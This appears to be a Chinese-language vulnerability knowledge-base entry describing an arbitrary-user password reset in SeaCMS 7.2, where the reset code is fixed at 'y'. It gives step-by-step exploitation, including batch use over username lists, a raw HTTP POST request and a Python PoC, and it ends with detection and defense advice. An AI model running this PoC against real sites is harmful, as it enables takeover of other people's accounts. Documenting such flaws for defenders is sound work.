---
id: web-generic-auth-seacms72-repswcode-default-y-password-reset
title: SeaCMS 7.2 前台找回密码 repswcode 默认/重置后固定为 y：POST member.php?mod=repsw4 即可重置任意用户密码
type: scenario
domain: web
path: web/generic/auth
technique: seacms-repswcode-fixed-default-y-any-user-password-reset
tags:
- web
- auth
- password-reset
- seacms
- cms
- account-takeover
- default-value
cve: []
severity: high
confidence: high
status: verified
affected_versions: SeaCMS 7.2
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:40:23+08:00'
  notes: 已对照原文与全部 14 张图片核对：注册/重置后 repswcode 固定为 y、member.php mod=repsw4 判等逻辑、reg.php INSERT、日志与数据库截图、PoC 一致；修正了 acode 非固定值的表述；原文头部明确标注该 CMS 7.2（code 指向其官网），affected_versions 保留。
url: /docs/web/generic/auth/web-generic-auth-seacms72-repswcode-default-y-password-reset/
draft: false
kb_aliases:
- repswcode=y 任意用户密码重置
- Seacms 7.2 任意用户密码重置
- 海洋CMS 找回密码 授权码 y
- member.php mod=repsw4 越权重置
---

## 一句话结论

SeaCMS 7.2 的找回密码授权码 `repswcode` 在注册时被固定写成 `y`，且每次密码重置成功后又被写回 `y`；`member.php?mod=repsw4` 只比较提交的 `repswcode` 与数据库里该用户的 `repswcode` 是否相等。因此未登录攻击者只要知道目标用户名，用 `repswcode=y` 提交 `repsw4` 的重置表单（`repswname=目标用户&repswnew1=新密码&repswnew2=新密码`），即可把任意用户的密码改成自己指定的值并接管账号。

## 原理

- **注册即固定**：`reg.php` 的 INSERT 把 `repswcode` 字段值写死为 `'y'`（`...VALUES (...,'$acode','y','y')`，其中 repswcode 与 msgstate 两列写死为 `'y'`；acode 为 `$acode=md5($cfg_dbpwd.$cfg_dbname.$cfg_dbuser.$randtime)` 构造的唯一码，非固定值）。
- **重置接口的校验**：`member.php` 的 `mod=repsw4` 分支取 `$_POST['repswname']`、`$_POST['repswcode']`、`repswnew1`、`repswnew2`；查询 `select * from sea_member where username='$repswname'` 得到该用户的 `repswcode2`，仅做 `if($repswcode != $repswcode2)` 判等（非空即可）。
- **重置后又被设回 y**：`update sea_member set password='$pwd',repswcode='y' where username='$repswname'` —— 每次成功重置后 `repswcode` 又回到默认的 `y`。
- **所以**：只要目标用户的 `repswcode` 是默认值 `y`（注册后的默认状态，或完成过一次重置之后），提交 `repswcode=y` 就能通过校验并改密。`mod=repsw3` 页面（`member.php?mod=repsw3&repswcode=y&repswname=targetUser`）也能正常打开新密码表单。
- **密码存储**：`$pwd = substr(md5($m_pwd),5,20)`（md5 后取 20 位）。
- **为什么成立**：授权码本应是「每用户随机、一次性」的凭据，这里实现为所有用户相同的固定值 `y`，等于没有授权码；作者查看数据库与 general_log 确认所有用户 repswcode 均为 y，且日志显示重置 User_B 时 `update ... set password=...,repswcode='y' where username='User_B'` 成功。

## 触发条件

- 目标为 SeaCMS 7.2（前台会员/找回密码功能开启）。
- 目标用户的 `sea_member.repswcode` 为默认值 `y`（注册默认；或该用户完成过一次密码重置后被设回 `y`；若其发起过重置请求未完成，值会变成随机 md5，此时 `y` 不匹配）。
- 攻击者知道目标用户名，未登录即可访问 `member.php`。

## 利用步骤

1. 注册测试账号，按找回密码流程走一遍：`member.php?mod=repsw` 输入用户名 → 收到邮件链接形如 `member.php?mod=repsw3&repswcode=<md5>&repswname=User_A`。
2. 把 `repswcode` 改成 `y` 访问：`member.php?mod=repsw3&repswcode=y&repswname=User_A`，确认可直接进入设置新密码表单。
3. 直接 POST 重置目标用户：

   ```http
   POST /member.php?mod=repsw4 HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   cckb=%E6%8F%90%E4%BA%A4&repswname=targetUser&repswnew1=12341234&repswnew2=12341234&repswcode=y
   ```

4. 页面返回「密码重置成功，请使用新密码登陆！」→ 用新密码登录目标账号。
5. 批量：按用户名清单重复第 3 步（无需登录态）。

## PoC

```python
import requests
session = requests.Session()
paramsGet = {"mod": "repsw4"}
paramsPost = {"cckb": "提交", "repswname": "targetUser", "repswcode": "y",
              "repswnew1": "12341234", "repswnew2": "12341234"}
headers = {"Content-Type": "application/x-www-form-urlencoded",
           "Referer": "http://target/member.php?mod=repsw3&repswcode=y&repswname=targetUser"}
cookies = {"PHPSESSID": "<任意会话>"}
r = session.post("http://target/member.php", data=paramsPost, params=paramsGet, headers=headers, cookies=cookies)
print(r.status_code, r.content)
```

```text
GET /member.php?mod=repsw3&repswcode=y&repswname=targetUser HTTP/1.1
→ 返回新密码设置表单（未提示授权码过期）
POST /member.php?mod=repsw4 (repswcode=y, repswname=targetUser, repswnew1=repswnew2=12341234)
→ 系统提示：密码重置成功，请使用新密码登陆！
```

## 变体与关联

- 同族任意用户密码重置：[[web-generic-auth-mkcms-repass-username-email-match-hardcoded-123456]]、[[web-generic-auth-ignoreauth-resetpass-username-hardcoded-password]]、[[web-generic-auth-uid-resetpwd-hardcoded-default-password]]。
- 变体：其它「找回密码/授权码」字段的默认值、固定值、可预测值；`repswname` 上有 SQL 拼接面（`username='$repswname'`，作者未利用）；重置成功后 repswcode 回写 `y` 这一点使漏洞可反复利用。
- 边界：若用户曾发起重置未完成（repswcode 已变为随机 md5）则需先等其完成一次重置；管理员若把 repswcode 改为随机值（原文给出的 randomkeys(10) 修复）则失效。

## 检测与防御

- 检测：访问日志中出现 `mod=repsw4` 且 `repswcode=y`（非随机长串）的重置请求；匿名会话直接提交重置表单；短时间多个不同 `repswname` 的重置行为。
- 防御：授权码必须随机（如 `randomkeys(10)`，10 位随机字符）、与用户绑定、一次性且有有效期；注册时用随机码/空值而非 `y`，重置后清空/轮换而不是写回 `y`；重置接口加 CSRF 与频率限制；对 `repswname` 参数化查询。
